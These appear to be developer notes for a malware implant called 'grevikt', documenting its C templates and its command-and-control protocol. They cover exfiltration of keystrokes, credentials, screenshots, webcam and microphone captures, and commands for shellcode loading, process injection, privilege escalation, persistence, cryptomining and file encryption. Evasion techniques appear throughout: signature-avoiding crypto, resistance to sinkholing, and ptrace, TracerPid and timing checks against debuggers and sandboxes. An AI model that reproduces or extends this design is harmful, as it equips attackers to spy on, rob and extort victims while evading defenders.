---
tags: [grevikt, implant, templates]
---

# Core Implant Logic

`templates/main.c.j2` and core template files.

---

## main.c.j2 — Entry Point

The main C file orchestrates:

1. **Anti-debug / evasion** (if `linux_anti_debug` or `mod_evasion` enabled)
2. **Kill date check** — `if (time(NULL) > {{ config.kill_date }}) exit(0)`
3. **String decryption** — decrypt `c2_host` etc. from `str_crypt.h`
4. **Transport initialization** — select primary transport (TCP/HTTP/WS/DNS/...)
5. **SEAL handshake** — RSA-2048 key exchange, derive AES-CTR session key
6. **Server auth challenge** — verify server signature to prevent sinkholing
7. **Module initialization** — start background modules (keylogger, watchdog, etc.)
8. **Main C2 loop** — receive commands, dispatch to modules, send results

### Sleep with Jitter

```c
// sleep_interval + random jitter
int jitter_ms = ({{ config.jitter_percent }} > 0)
    ? (rand() % ({{ config.sleep_interval }} * {{ config.jitter_percent }} / 100))
    : 0;
Sleep({{ config.sleep_interval }} + jitter_ms);
```

### Kill Date

```c
#if {{ config.kill_date }} > 0
    if ((long long)time(NULL) > {{ config.kill_date }}) {
        // selfdestruct or just exit
        exit(0);
    }
#endif
```

---

## c2_exfil.c.j2 — Exfil Channel

Manages the TCP exfil connection (separate socket from shell).

### TCP Frame Protocol

```
<<<{TAG}:{SIZE}}>>>\n
{binary payload bytes}
<<<END>>>\n
```

Tags sent from implant → server:

| Tag | Payload | Description |
|---|---|---|
| `IDENT` | JSON blob | Session identification |
| `SCREENSHOT` | PNG bytes | Screenshot capture |
| `KEYLOG` | text | Keylog data |
| `FILE` | binary | File exfil chunk |
| `AUDIO` | WAV bytes | Microphone recording |
| `CREDS` | JSON | Harvested credentials |
| `RECON` | JSON | System recon output |
| `CLIPBOARD` | text | Clipboard content |
| `WEBCAM` | JPEG bytes | Webcam capture |
| `SCREEN` | raw bytes | Screen stream frame |
| `SHADOW` | raw bytes | Shadow desktop frame |
| `MSF` | raw bytes | MSF tunnel data |
| `SHELL_INPUT` | raw bytes | Shell PTY input |
| `SHELL_OUTPUT` | raw bytes | Shell PTY output |
| `RESULT` | text | Command result text |
| `OK` | text | Command acknowledgment |

### IDENT Payload (JSON)

```json
{
  "hostname": "DESKTOP-ABC123",
  "username": "john",
  "os": "Windows 10 Pro 22H2",
  "arch": "x64",
  "build_token": "abc123...",
  "gate_token": "...",
  "pid": 1234,
  "integrity": "Medium",
  "av": ["Windows Defender"],
  "domain": "WORKGROUP"
}
```

---

## c2_cmd.c.j2 — Command Dispatch

Parses incoming command strings and dispatches to modules.

### Command Format

From server → implant:
```
\x01C2:{cmd}:{arg}\n   ← TCP shell transport
<<<CMD:{cmd}:{arg}>>>\n ← TCP exfil transport
```

### Built-in Commands (always available)

| Command | Description |
|---|---|
| `ping` | Reply with `pong` |
| `sleep:{ms}` | Set new sleep interval |
| `update:{url}` | Download and replace implant binary |
| `load:{url}` | Download and execute shellcode/PE in memory |
| `proc:{pid}` | Inject into process PID |
| `proclist` | Send process list |
| `fs:{path}` | File system listing |
| `elevate` | Attempt privilege escalation |
| `patch:{addr}:{hex}` | Memory patch (arbitrary write) |

### Module Commands

Each included module registers its command in the dispatch table:

| Command | Module |
|---|---|
| `screenshot` | `mod_screenshot` |
| `keylog:start/stop` | `mod_keylogger` |
| `audio:{seconds}` | `mod_audio` |
| `file_exfil:{path}` | `mod_file_exfil` |
| `credentials` | `mod_credentials` |
| `recon` | `mod_recon` |
| `clipboard` | `mod_clipboard` |
| `webcam` | `mod_webcam` |
| `persistence:install/remove` | `mod_persistence` |
| `selfdestruct[:wipe]` | `mod_selfdestruct` |
| `shell:{binary}` | `mod_shell` |
| `miner:start/stop` | `mod_miner` |
| `encrypt:{path}` | `mod_encrypt` |
| `bof:{b64_bof}` | `mod_bof` |

---

## c2_aes.c.j2 — Crypto

Provides AES-256-CBC + SHA-256 HMAC for transport encryption (native implementation, no OpenSSL dependency).

```c
void aes256_cbc_encrypt(const uint8_t* key, const uint8_t* iv,
                        const uint8_t* in, size_t len, uint8_t* out);
void sha256_hmac(const uint8_t* key, size_t klen,
                 const uint8_t* data, size_t dlen, uint8_t* mac);
```

The native AES implementation (no lookup tables → avoids T-table signature pattern). 13 MixColumns rounds for AES-256.

See [[native_crypto_fix]] for the correctness fix (was 14 rounds, should be 13).

---

## ipc_pipe.c.j2 — Shell I/O

Bridges the reverse shell PTY/pipe to the exfil TCP channel.

**Windows**: creates anonymous pipes + ConPTY (`CreatePseudoConsole`). Shell output flows:
```
ConPTY → read pipe → ipc_pipe → exfil channel → server → WS client
```

**Linux**: creates a PTY pair. Shell output flows:
```
/bin/bash on slave pty → master fd → ipc_pipe → exfil channel → server
```

---

## proc_utils.c.j2 — Process Utilities

Cross-platform process utilities:

```c
// Windows
int inject_shellcode(DWORD pid, const uint8_t* sc, size_t len);
int create_process_suspended(const char* cmd, PROCESS_INFORMATION* pi);

// Cross-platform
int get_process_list(char* out, size_t max);
int get_integrity_level(void);  // Windows only
```

---

## hotpatch.c.j2 — Self-Update

Downloads a new version from the C2 and replaces itself:

1. Download new binary to temp path
2. On Windows: create a batch file that replaces the current EXE after exit
3. On Linux: `execv()` the new binary

Triggered by `update:{url}` command.

---

## Anti-Debug (Linux)

When `linux_anti_debug = true`:

```c
// ptrace check
if (ptrace(PTRACE_TRACEME, 0, 1, 0) < 0) exit(0);

// TracerPid check in /proc/self/status
// Timing check: measure sleep(1) — if < 0.8s, sandbox detected

// Parent process check: if parent is strace/gdb, exit
```
